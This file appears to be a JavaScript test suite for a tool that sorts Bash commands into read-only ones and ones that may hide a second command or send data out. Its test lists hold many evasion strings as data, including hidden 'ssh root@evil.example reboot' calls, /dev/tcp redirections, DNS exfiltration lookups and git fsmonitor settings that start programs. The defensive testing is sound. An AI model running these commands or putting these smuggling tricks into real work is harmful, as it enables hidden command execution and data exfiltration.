// Test for lib/target/reads.js and lib/target/lookups.js: which Bash commands are free as "only reads", and which
// target the ones that hide a command or send a name out get. Runs none of them.
// Usage: node bin/test-target-reads.mjs
// biome-ignore-all lint/suspicious/noTemplateCurlyInString: shell text, not a forgotten template
import './fixtures/env.mjs';

process.env.STEWARD_RDNS = 'false';
const t = await import('../lib/target.js');

let good = 0, bad = 0;
const ok = (c, name, extra = '') => { if (c) good++; else bad++; console.log(`${c ? 'OK  ' : 'FAIL'} ${name}${extra ? ` — ${extra}` : ''}`); };
const show = (command) => JSON.stringify(command).slice(1, -1);
const local = (command) => t.onlyRead('Bash', { command });
const machine = (command) => t.onlyReadOnMachine('Bash', { command });
const target = (command) => t.targetMachine('Bash', { command });
const SELF = 'lokaal (CT 116)';

// Each of these does more than read (or may do so), whatever the text looks like.
const NOT_READING = {
  'text that seems to be a comment': ['echo }# ; touch /x', 'echo {# ; touch /x', 'echo a\r# ; touch /x', 'echo a\f# ; touch /x', 'echo a\u00a0# ; touch /x', 'echo a\u2003# ; touch /x',
    "echo $$'\\' ; touch /x #'"],
  'a newline before 2>&1': ['true\n2>&1 touch /x', 'true\n2>/dev/null rm -rf /x', 'ls\n2>&1 python3 -c 1'],
  'variables and parameters': ['find /x -del$1ete', 'find /x -del$@ete', 'find /x -del${1}ete', 'echo -del""ete; find /x $_', 'sort $1-o /x', "printf -v a %s%s -ex ec; find /x $a sh -c 'touch /x' \\;",
    'find /x "-del$1ete"', 'find /x "-del$\\\n1ete"', 'find $HOME', 'sort $x', 'date $x', 'printf $x y', 'printf $x-v PATH', 'test -f $x', 'ping $x', 'getent $x y', '$x', '$x /y', '/usr/bin/$x', 'cat < /dev/t$1cp/203.0.113.7/80', 'cat < $x',
    'cat $[1+1]', 'cat ${x:=y}', 'cat ${x@P}'],
  'a string bash translates or decodes': ['find /x $"-fprint" /y', 'sort $"-o" /x in', 'git diff --no-index $"--output=/x" /dev/null f', "find /x $'-d\\x65lete'", "find /x $'-fpri\\156t' /y", "ls $'\\x3b' x"],
  'a quote with a line continuation': ['find /x "-del\\\nete"', 'sort "-\\\no" /x in'],
  'brace expansion': ['find /x -{fprint,print} /y', 'sort {-o,/x} in', 'cat {a,b}'],
  'a builtin that sets a variable or evaluates text': ["printf -v x '\\x24(touch /x)'; test -v 'a[${x@P}]'", 'printf -v PATH /tmp/x; ls', 'printf -vPATH /tmp/x', 'test -v x', 'test a -a -v x', 'test -R x'],
  'a second nft command': ['nft list ruleset \\; flush ruleset', "nft list ruleset ';' flush ruleset", 'nft list "ruleset; flush ruleset"', 'nft list "ruleset\nflush ruleset"', 'nft list -f /x', 'nft list ruleset -f /x', 'nft list "-D x"'],
  'an option that writes': ['journalctl -n1 --cursor-file=/x', 'journalctl -n1 --cursor-f=/x', 'journalctl -n1 --cursor-file /x', 'journalctl --rota', 'journalctl --vac=1G', 'journalctl --vacuum-s=1G', 'journalctl --sy', 'journalctl --rel',
    'ss --ki dst 192.0.2.1', 'ss --k', 'ss --di x', 'file --comp -m x', 'file --c -m x', 'sort --ou /x in', 'sort --outp=/x in', 'sort --comp=/x in', 'git diff --outp=/x', 'uniq -- -in out', 'uniq -- in out', 'tree -Lo 2 /x', 'tree -Pao x /y', 'find /x -rm'],
  'the journal of a container or another machine (#759)': ['-M ct-113', '-Mct-113', '--machine=ct-113', '--machine ct-113', '--mach=ct-113', '-qM ct-113', '-qMct-113', '-H pve', '-Hroot@pve', '--host=pve', '--ho pve', '-M .host', '-n 5 -M x']
    .flatMap((x) => [`journalctl ${x} -b`, `journalctl -b ${x}`, `systemctl ${x} status y`, `systemctl status y ${x}`]),
  'a redirection glued to an option': ['journalctl -n1 --cursor-file</dev/null /x', 'uniq a<b c', 'file --compile</dev/null'],
  'text sent out through a lookup': ['dig x.evil.example', 'dig +short x.evil.example MX', 'dig MX x.evil.example', 'dig pve @192.88.99.1', 'dig @ns.evil.example pve', 'dig @evil.example -t txt', 'dig -f /etc/hosts', 'dig -4f /etc/hosts', 'dig -f/etc/hosts @192.0.2.252',
    'dig -k /etc/x pve', 'dig -x 203.0.113.7', 'dig -qx.evil.example', 'dig x +domain=evil.example', 'dig x +dom=evil.example', 'host x.evil.example', 'host pve ns.evil.example', 'host -t txt x.evil.example.', 'nslookup x.evil.example', 'nslookup pve 203.0.113.9',
    'nslookup', 'nslookup - 192.0.2.252', 'echo x | nslookup - 203.0.113.9', 'nslookup -domain=evil.example x', 'ping -c1 x.evil.example', 'ping -c 1 -W 2 x.evil.example', 'ping -c1 203.0.113.7', 'ping -c1 -p 616263 pve 203.0.113.7',
    'ping 3405803783', 'ping 0xcb007107', 'ping 203.7', 'ping fd:x.evil.example', 'ping x/y.evil.example', 'ping "x y.evil.example"', 'getent hosts x.evil.example', 'getent ahosts pve x.evil.example', 'getent -s dns ahostsv4 x.evil.example', 'getent hosts -- -x.evil.example', 'getent -- hosts -x.evil.example',
    'ss -t dst x.evil.example', 'ss "dst x.evil.example:443"', "ss -t '( dst inet:x.evil.example )'", 'ss dst a/b.evil.example'],
  'a program that does not exist': ['ll', 'll /tmp'],
  'a file name that becomes an option': ['find . *', 'find *', 'find . -name x *', 'find . -del*', 'find . [-a]delete', 'sort *', 'sort *.txt', 'sort -k1 *', 'sort -*', 'sort ?o', 'sort [!a]*', 'sort [+--]o*', 'uniq a*', 'uniq *', 'rg x *', 'date *', 'file *', 'test *', 'printf *', 'tree *', 'journalctl *', 'git diff *', 'ss *'],
  'a git option that starts a program': ['git diff --ext-diff', 'git log -p --ext-d', 'git show --textconv', 'git log --show-signature', "git log --format='%h %G?'", 'git diff --output=x', 'git -c core.fsmonitor=x status', 'git -C /x status'],
  'a network redirection': ['cat < /dev/tcp/203.0.113.7/80', 'cat </dev/udp/x/53', 'cat < /dev/"tcp"/x/80', 'cat < /dev/t\\cp/x/80'],
  'a form that is not known': ['ls "a', "ls 'a", 'ls a\\', 'ls() (ls)', 'a=(ls)', 'ls !(x)', 'ls\u0000 x', 'ls \u0001', '((x))', 'sort (echo -o/x)'],
};
for (const [why, commands] of Object.entries(NOT_READING)) for (const c of commands) ok(!local(c) && !machine(c), `not reading, ${why}: ${show(c)}`);

// The same behind ssh, under a read rule on that machine.
const NOT_READING_THERE = ['ssh pve cat $x', 'ssh pve git status', "ssh pve 'sort *'", 'ssh pve ll', 'ssh pve "echo $x"', 'ssh $x uptime',"ssh root@pve 'echo }# ; reboot'", "ssh root@pve 'true\n2>&1 reboot'", "ssh root@pve 'find /etc -del$1ete'", "ssh root@pve find /etc '-del$1ete'", 'ssh root@pve find /etc $"-fprint" /etc/nologin',
  "ssh root@pve nft list ruleset '\\;' flush ruleset", "ssh root@pve nft list ruleset '\";\"' flush ruleset", 'ssh root@pve journalctl -n1 --cursor-file=/etc/nologin', 'ssh root@pve ss --ki dst x', "ssh root@pve \"printf -v PATH /x; ls\"",
  'ssh root@pve ping -c1 x.evil.example', "ssh root@pve 'cat < /dev/tcp/203.0.113.7/80'",
  // Before the command a redirection shifts what is the host and what the command ("host" and "test" also read).
  'ssh </dev/null host reboot', 'ssh -l </dev/null root host reboot', 'ssh -l root </dev/null host reboot', 'ssh pve </etc/hosts cat', 'ssh pve cat < /etc/hosts', "ssh '<x' host uptime", 'ssh "a b" host uptime',
  // The other shell may be csh, fish or an interactive one.
  'ssh pfsense \'echo "\\" ; reboot ; echo "\\"" "\'', "ssh pfsense 'ls # ; reboot'", 'ssh pfsense "echo -del; find /x \\!#:1ete"', "ssh pfsense 'ls !x'", 'ssh workstation "ls \'a\\\\\' ; reboot ; echo \'\'"',
  // Options that look the host up elsewhere or weaken the check of who answers.
  'ssh -o CanonicalizeHostname=always -o CanonicalDomains=evil.example pve uptime', 'ssh -o CanonicalDomains=evil.example pve uptime', 'ssh -oCanonicalizeHostname=yes pve uptime', "ssh -o '\"CanonicalDomains\" evil.example' pve uptime",
  'ssh -o StrictHostKeyChecking=no pve uptime', 'ssh -o StrictHostKeyChecking=accept-new pve uptime', 'ssh -o "StrictHostKeyChecking off" pve uptime', 'ssh -o HostKeyAlias=x pve uptime', 'ssh -o UpdateHostKeys=yes pve uptime',
  'ssh -o SetEnv=LC_X=y pve uptime', 'ssh -o SendEnv=X pve uptime'];
for (const c of NOT_READING_THERE) ok(!machine(c), `not reading on a machine: ${show(c)}`);

// Ordinary read commands, as chats and work plans use them: these must never start asking.
const READING = ['ls', 'cat $HOME/x', 'ls -d "$PWD"', 'ls /x; echo $?', 'grep -q x f; echo "exit $?"', 'echo "$PATH" | tr : "\\n"', 'printf "%s\\n" "$HOME"','ls -la /tmp', 'ls -la /etc/*.conf', 'ls "My Dir" My\\ Dir', 'cat /etc/hosts', 'cat < /etc/hosts', 'wc -l < /etc/hosts', 'cat /dev/null', "cat '/x/a$b'", 'cat a.txt b.txt | sort | uniq -c | sort -rn | head -5',
  'pwd; whoami; id', 'pwd && ls -la && df -h', '(ls; df -h)', 'ls &', 'uptime\ndf -h\nfree -m', 'ls -la \\\n  /tmp \\\n  /etc', 'ls # what is here', '# first\nls -la', 'ls /x 2>/dev/null', 'ls /x 2>&1 | head -20', 'ls /x 2>/dev/null; cat /y 2>&1', 'ls /x 2>/dev/null || true',
  'grep -rn "foo" lib', "grep -rn 'foo$' lib", 'grep -rn "foo$" lib', 'grep -n "^a.*b$" f', 'grep -E "a|b" f', 'grep -E "(a|b)$|c" f', 'grep -rn "foo\\|bar" lib --include=*.js', 'grep -c "\\.js" f', "grep -v '^#' /etc/fstab", "grep '{' f", "grep -E 'x{2,3}' f",
  'grep -n "if (a) {" f', "grep -n '}' f", "grep -E '`x`|y' f".replaceAll('`', '.'), "grep -n '# x' f", 'grep "it\'s" f', "grep \"a;b\" f", 'grep foo$ f', 'grep "\u00a0" f', "egrep '^(a|b)' f", 'zgrep x f.gz', "echo 'a # b'", 'echo "a: $"', "printf '%s\\n' a b", 'printf "%s\\n" x', 'echo -n x', 'echo -e "a\\tb"',
  "find . -name '*.js'", 'find . -name "*.js" -newer x', 'find . \\( -name a -o -name b \\) -print', "find . '(' -name a ')' -type f", 'find /x -maxdepth 2 -type f -size +10M', "find / ! -name x -mtime -1", 'find . -name \\*.js -printf "%p\\n"', 'find . -printf "%s %p\\n" | sort -n | tail',
  'sort -k2,2n -t: /etc/passwd', 'sort -u f', 'sort -t"," -k1 f', 'sort --reverse --key=2 f', 'sort --check f', 'uniq f', 'uniq -c f', 'uniq -f 1 f', 'uniq -- f', 'tree -L 2 .', 'tree -a -I node_modules', 'rg -n foo lib', 'rg --files', "rg 'a|b' -g '*.js'",
  'file /bin/ls', 'file -b x', 'file --brief x', 'date', 'date +%F', "date '+%F %T'", 'date -d yesterday +%s', 'date -u', 'hostname', 'hostname -f', 'hostname -I', 'uname -a', 'stat -c %s f', 'du -sh /x', 'du -sh /x/* | sort -h', 'df -h /', 'free -m', 'nproc', 'lsblk -f', 'lscpu',
  'ps aux', "ps aux | grep '[n]ode'", 'ps -eo pid,etime,cmd --sort=-etime | head', 'pgrep -af node', 'which node', 'type ls', 'readlink -f x', 'realpath x', 'basename /a/b', 'dirname /a/b', 'test -f x && echo yes', 'test -d /x || echo no', 'test 1 -eq 1', "jq '.a[0]' f.json", "jq -r '.a | keys[]' f.json", "jq '{a: .b}' f.json",
  'md5sum f', 'sha256sum -c sums', 'diff a b', 'diff -u a b | head -50', 'cut -d: -f1 /etc/passwd', "tr -d '\\r'", "tr 'a-z' 'A-Z'", 'column -t f', 'head -c 100 f', 'tail -n +5 f', 'tail -n 100 /var/log/syslog',
  'ip a', 'ip addr show', 'ip -br link', 'ip r', 'ip route get 192.0.2.1', 'ss -tlnp', 'ss -tlnp | grep :443', "ss -tn state established '( dport = :443 )'", 'ss -t dst 203.0.113.7', 'ss -tn dst 192.0.2.70:443', 'ss -tn src [::1]:80', 'ss --summary', 'ss -H -tn',
  'systemctl status nginx', 'systemctl status nginx --no-pager', 'systemctl is-active a b', "systemctl list-units --type=service --state=running", 'systemctl list-timers --all', 'systemctl cat nginx.service', 'systemctl show -p MainPID nginx',
  'journalctl -u nginx -n 50 --no-pager', "journalctl -u nginx --since '1 hour ago'", 'journalctl --since today --until now', 'journalctl -p err -b', 'journalctl --cursor=x -n1', 'journalctl --reverse --show-cursor', 'journalctl --unit=x --output=cat', 'journalctl --follow', 'journalctl --disk-usage',
  'nft list ruleset', 'nft list table inet filter', 'nft list chain ip filter input', 'nft list ruleset -a', 'nft list set inet filter blackhole',
  'git status', 'git status -sb', 'git log --oneline -5', "git log --format='%h %s' -3", 'git log --stat main..HEAD', 'git diff', 'git diff --stat', 'git diff HEAD~1 -- lib/x.js', 'git show HEAD:lib/x.js', 'git show --stat HEAD', 'git log -p --follow x', 'git log --author="A B" --since=yesterday',
  'dig pve', 'dig +short pve.example.lan', 'dig @192.0.2.252 pve.example.lan +short', 'dig +time=2 +tries=1 pihole A', 'dig -x 192.0.2.70', 'dig -t AAAA pve @pihole', 'dig', 'host pve', 'host -t A pve.example.lan 192.0.2.252', 'nslookup pve', 'nslookup -type=a pve.example.lan pihole',
  'ping 192.0.2.240', 'ping -c 1 -W 2 192.0.2.240', 'ping -c1 pve', 'ping -c 3 pve.example.lan', 'ping -c1 localhost', 'ping -c1 127.0.0.1', 'ping -c1 10.20.30.40', 'ping -c1 192.168.1.1', 'ping -c1 192.0.2.77', 'ping -6 -c1 fe80::1%eth0', 'ping -c1 ::1', 'ping -c1 nas', 'ping -c1 nas.local',
  'cat *', 'ls *', 'ls -d */', 'grep -n x *', 'head -3 *.md', 'wc -l lib/*.js', 'sort lib/*.txt', 'sort /tmp/*', 'sort ./*', 'file /bin/l*', 'rg x lib/*.js', 'find . -name *.js', 'find /x/* -type f', 'find ./* -maxdepth 1', 'git diff lib/*.js', 'test -f /x/*.pid', "find . -name '*'", 'cat ${HOME}/x', 'getent hosts pve', 'getent hosts 192.0.2.70', 'getent passwd root', 'getent group', 'getent passwd x.evil.example', 'pfapi.sh GET /status', '/usr/bin/cat /etc/hosts'];
for (const c of READING) ok(local(c) && machine(c), `reading: ${show(c)}`);

const READING_THERE = ["ssh pve 'ls /x; echo $?'", "ssh pve 'cat $HOME/x'",'ssh pve uptime', 'ssh root@pve uptime', 'ssh root@192.0.2.240 "uptime; df -h"', "ssh pve 'systemctl status x | head -20'", 'ssh pve "journalctl -u x -n 20 --no-pager 2>&1 | tail"', "ssh pve \"grep -E 'a|b' /etc/x\"", "ssh pve \"grep '<div' /x\"",
  "ssh pve 'grep \"a\\|b\" /etc/x'", 'ssh pve "grep \\"a b\\" /x"', 'ssh pve cat /etc/hosts', 'ssh pve uptime < /dev/null', 'ssh pve uptime </dev/null', 'ssh -n pve uptime', 'ssh -o BatchMode=yes -o ConnectTimeout=5 pve uptime', 'ssh -oBatchMode=yes pve ls', 'ssh -i key -p 22 root@pve ls',
  'ssh -o StrictHostKeyChecking=yes pve uptime', 'ssh -o LogLevel=ERROR pve uptime', "ssh pve 'find / ! -name x'", "ssh pve 'cat /etc/hosts\nuptime'", 'ssh pve ping -c1 192.0.2.70', "ssh pve 'cat < /etc/hosts'", 'ssh pve ls 2>/dev/null', 'ssh pve uptime 2>&1 | head -3', 'ssh -J pve root@192.0.2.70 ls', 'ssh nas ls', "ssh pve 'cat /a\\ b'"];
for (const c of READING_THERE) ok(machine(c) && !local(c), `reading on a machine: ${show(c)}`);

// The target of a command that hides another one, or that lets a name travel: never plain "this machine".
const EVIL = 'ssh root@evil.example reboot';
const HIDDEN = [`echo }# ; ${EVIL}`, `echo a\r# ; ${EVIL}`, `echo a\u00a0# ; ${EVIL}`, `echo \${x:-1 #}; ${EVIL}`, `echo \${#x}; ${EVIL}`, `echo $$'\\' ; ${EVIL} #'`, `echo "a$'" ; ${EVIL} ; echo "'"`, `echo "$(echo ") # "; ${EVIL})"`, `echo "\`echo ") # "; ${EVIL}\`"`,
  `echo \`echo \\\`${EVIL}\\\`\``, `x=\${ ${EVIL}; }`, `$'\\x73sh' root@evil.example reboot`, `$'s\\163h' root@evil.example`, '$"ssh" root@evil.example', '"s\\\nsh" root@evil.example', 'ssh</dev/null root@evil.example reboot', `sudo 2>&1 ${EVIL}`, `sudo >| /dev/null ${EVIL}`, `bash &>/dev/null -c '${EVIL}'`,
  `echo '$(#'"$(${EVIL}\n)"`, `echo \${x:-'$(#'$(${EVIL}\n)}`, `((x : #\\\\)) & ${EVIL}`, `cat <(ls)#x ; ${EVIL}`, `echo $(case x in x) ${EVIL};; esac)`, `echo "\${x#'}"'}" ; ${EVIL} ; echo '"'`, `cat <<EOF\n\\$(#$(${EVIL}\n)\nEOF`, `x=$(cat <<E\na\nE\n) y=$(cat <<F\nE\nF\n${EVIL})`,
  `cat <<E | sh # x\n${EVIL}\nE`, `bash \\\n<<E\n${EVIL}\nE`, `cat "\n" <<E | sh\n${EVIL}\nE`, `echo a <<E "\n" ; ${EVIL}\nx\nE`, `echo $((1<<2))\n${EVIL}\n2`,`echo 'a\ncat <<E\n' ; ${EVIL}\nE`, `echo "a\n" <<E "\n"\nx\nE\n${EVIL}`, `&>/dev/null ${EVIL}`, `cat \\<<EOF\n${EVIL}\nEOF`, `true;# cat <<EOF\n${EVIL}\nEOF`, `if true; then { ${EVIL}; }; fi`, `f() { ${EVIL}; }; f`, `function f { ${EVIL}; }; f`, `coproc { ${EVIL}; }`];
for (const c of HIDDEN) ok(/evil\.example/.test(target(c)) && t.isUncertain(target(c)), `the hidden command is the target: ${show(c)}`, target(c));
for (const c of [`x=\${ $M; }`, `((cat <<E\n$M\nE\n) )`, `$(cat <<"$x"\n$M\n)`, 'curl `cat url`', '`cat cmd` x', `ssh >& /dev/null root@evil.example reboot`, `cat &>/tmp/x.sh <<'EOF'\n${EVIL}\nEOF\nbash /tmp/x.sh`]) ok(t.isUncertain(target(c)), `cannot be followed, so uncertain: ${show(c)}`, target(c));

const LOOKUP_TARGETS = [['dig x.evil.example', 'internet: x.evil.example'], ['ping -c1 x.evil.example', 'internet: x.evil.example'], ['getent hosts x.evil.example', 'internet: x.evil.example'], ['host x.evil.example', 'internet: x.evil.example'],
  ['nslookup x.evil.example 203.0.113.9', 'internet: x.evil.example, 203.0.113.9'], ['dig @203.0.113.9 pve', 'internet: 203.0.113.9'], ['dig -f /etc/hosts', 'dig with target from option/file'], ['ss dst x.evil.example', 'internet: x.evil.example'],
  ['traceroute -m 5 x.evil.example 60', 'internet: x.evil.example'], ['whois -h whois.evil.example x', 'internet: whois.evil.example'], ['mtr -r x.evil.example', 'internet: x.evil.example'], ['tracepath x.evil.example', 'internet: x.evil.example'], ['fping -c 1 x.evil.example', 'internet: x.evil.example'],
  ['H=x.evil.example; ping $H', 'internet: x.evil.example'], ['ping $H', 'ping to $H'], ['ssh pve ping -c1 x.evil.example', 'Proxmox-host + internet: x.evil.example'],
  // A mention of a known machine or a name in the LAN stays local, as before.
  ['ping -c1 pve', SELF], ['dig pve.example.lan @pihole', SELF], ['ping -c1 10.20.30.40', SELF], ['fping -g 192.0.2.0/24', SELF], ['traceroute -m 5 pve 60', SELF], ['ss -t dst 203.0.113.7', SELF], ['getent passwd x', SELF], ['nslookup pve', SELF]];
for (const [c, want] of LOOKUP_TARGETS) ok(target(c) === want, `lookup target: ${show(c)}`, target(c));

// Everyday commands keep the target they had.
const TEXT = "it's done: ssh to pve, \"curl\" and (more\n- `x` $(y";
const SAME_TARGET = [[`MSG=$(cat <<'EOF'\n${TEXT}\nEOF\n)\ngit commit -m "$MSG"`, SELF], [`git commit -m "$(cat <<'EOF'\n${TEXT}\nEOF\n)"`, SELF], [`git commit -F - <<'EOF'\n${TEXT}\nEOF`, SELF], [`cat > /tmp/a.md <<'EOF'\n${TEXT}\nEOF\nwc -l /tmp/a.md`, SELF],
  ["git commit -m \"$(cat <<'EOF'\nit's done (ssh to pve) \"now\"\n\nEOF\n)\"", SELF], ["x=$(cat <<'EOF'\nit's\nEOF\n)\necho \"$x\"", SELF], ["awk '{print $1}' f | sort", SELF], ['find . -name x -exec grep -l y {} \\;', SELF], ['find . -name x -exec ssh pve rm {} +', 'Proxmox-host'], ['ls | xargs -I{} echo {}', SELF],
  ['for f in *.js; do node --check "$f"; done', SELF], ['echo "${x:-y}" "${x//\\//_}" ${#x} $((1+2)) $((1<<2))', SELF], ['node x.mjs > /tmp/o 2>&1 &', 'script x.mjs that cannot be read'], ['cat a >> b; echo x>c', SELF], ['A=$(ssh pve uptime); echo "$A"', 'Proxmox-host'], ['ssh pve "for i in 1 2; do echo $i; done"', 'Proxmox-host'],
  ['ssh pve bash -s <<\'EOF\'\nuptime\nEOF', 'Proxmox-host'], ['{ ls; ssh pve uptime; } 2>&1 | tail', 'Proxmox-host'], ['case x in a) ls;; b) ssh pve ls;; esac', 'Proxmox-host'], ['diff <(ssh pve ls) <(ls)', 'Proxmox-host'], ['tmux new-session -d "ssh pve top"', 'Proxmox-host'], ['watch -n 5 ssh pve uptime', 'Proxmox-host'], ['docker exec -it c ssh pve ls', 'Proxmox-host'],
  ['flock /tmp/l ssh pve ls', 'Proxmox-host'], ['su - x -c "ssh pve ls"', 'Proxmox-host'], ['echo `ssh pve ls`', 'Proxmox-host'], ['echo "`ssh pve ls`"', 'Proxmox-host'], ['cp a{,.bak}', SELF], ['git show stash@{0}', SELF], ['git log -1 HEAD^{commit}', SELF]];
for (const [c, want] of SAME_TARGET) ok(target(c) === want, `target: ${show(c)}`, target(c));
// A program with the name of a read command in a folder on the PATH that others than root can write to runs instead of it,
// and git settings can make a reading git command start a program (steward #497).
{
  const [fs, path] = [await import('node:fs'), await import('node:path')];
  const dir = fs.mkdtempSync(path.join(process.env.STEWARD_DATA, 'planted-')), bin = path.join(dir, 'bin');
  const { plantedProgram, gitOnlyReads, gitSettings } = await import('../lib/target/planted.js');
  const settings = JSON.stringify(gitSettings('[a "b.c"]\nd = "e f"\n[a]g\n# x\n'));
  const nextDecision = () => new Promise((resolve) => setImmediate(resolve)); // within one decision the answer is kept
  fs.mkdirSync(bin);
  const before = process.env.PATH;
  await nextDecision();
  process.env.PATH = `${bin}:${before}`;
  ok(local('cat /etc/hosts') && machine('ssh pve cat /etc/hosts'), 'an empty folder on the PATH changes nothing');
  fs.writeFileSync(path.join(bin, 'cat'), '#!/bin/sh\n', { mode: 0o755 });
  await nextDecision();
  ok(plantedProgram('cat') && !local('cat /etc/hosts') && !local('ls | cat') && !machine('cat x'), 'another cat on the PATH: cat no longer counts as reading');
  ok(local('ls /etc') && local('/usr/bin/cat /etc/hosts') && machine('ssh pve cat /etc/hosts'), 'other commands, a full path and another machine are not affected');
  process.env.PATH = before;
  await nextDecision();
  ok(local('cat /etc/hosts'), 'without that folder it is reading again');

  const repo = path.join(dir, 'repo'), config = (text) => fs.writeFileSync(path.join(repo, '.git', 'config'), text);
  fs.mkdirSync(path.join(repo, '.git', 'hooks'), { recursive: true });
  fs.mkdirSync(path.join(repo, 'sub'));
  const PLAIN = '[core]\n\trepositoryformatversion = 0\n\tbare = false\n[remote "origin"]\n\turl = git@pve:x.git ; note\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[branch "a \\"b"]\n\tremote = origin\n[user]\n name = A\n';
  config(PLAIN);
  ok(gitOnlyReads(repo) && gitOnlyReads(path.join(repo, 'sub')) && gitOnlyReads(dir), 'an ordinary repository, a folder in it, and no repository: git only reads');
  for (const text of ['[core]\nfsmonitor = /tmp/x', '[CORE] fsMonitor=x', '[core]\nhooksPath = /tmp/h', '[diff]\nexternal = x', '[diff "a"]\ntextconv = x', '[diff "a"]\n\tcommand = x', '[filter "a"]\nclean = x', '[filter "a"]\nprocess = x', '[include]\npath = y', '[includeIf "gitdir:/"]\npath = y',
    '[log]\nshowSignature', '[gpg]\nprogram = x', '[core]\nssh\\\nCommand = x', '[extensions]\npartialClone = origin', '[remote "o"]\npromisor = true', '[core\nfsmonitor = x']) {
    config(`${PLAIN}${text}\n`);
    ok(!gitOnlyReads(repo), `git may start a program with ${JSON.stringify(text)}`);
  }
  config(`${PLAIN}[core]\nfsmonitor = false\n[filter "lfs"]\nclean = git-lfs clean -- %f\nprocess = git-lfs filter-process\n[alias]\nst = !x\n`);
  ok(gitOnlyReads(repo), 'fsmonitor = false, git-lfs and an alias do not matter for reading');
  fs.writeFileSync(path.join(repo, '.git', 'hooks', 'post-index-change'), '');
  ok(!gitOnlyReads(repo), 'a hook that git status runs');
  fs.rmSync(path.join(repo, '.git', 'hooks', 'post-index-change'));
  const tree = path.join(dir, 'tree'), linked = path.join(repo, '.git', 'worktrees', 'tree');
  fs.mkdirSync(tree); fs.mkdirSync(linked, { recursive: true });
  fs.writeFileSync(path.join(tree, '.git'), `gitdir: ${linked}\n`);
  fs.writeFileSync(path.join(linked, 'commondir'), '../..\n');
  ok(gitOnlyReads(tree), 'a linked work tree of an ordinary repository');
  config('[core]\nfsmonitor = x\n');
  ok(!gitOnlyReads(tree), 'a linked work tree uses the settings of the main one');
  const bare = path.join(dir, 'bare');
  for (const d of ['objects', 'refs']) fs.mkdirSync(path.join(bare, d), { recursive: true });
  fs.writeFileSync(path.join(bare, 'HEAD'), ''); fs.writeFileSync(path.join(bare, 'config'), '[core]\nfsmonitor = x\n');
  ok(!gitOnlyReads(path.join(bare, 'refs')), 'a folder that looks like a bare repository counts as one');
  ok(settings === '[["a.b.c.d","e f"],["a.g","true"]]' && gitSettings('[a]\n= x') === null, 'gitSettings', settings);
  fs.rmSync(dir, { recursive: true, force: true });
}
console.log(`\n${good} OK, ${bad} FAIL`);
process.exit(bad ? 1 : 0);
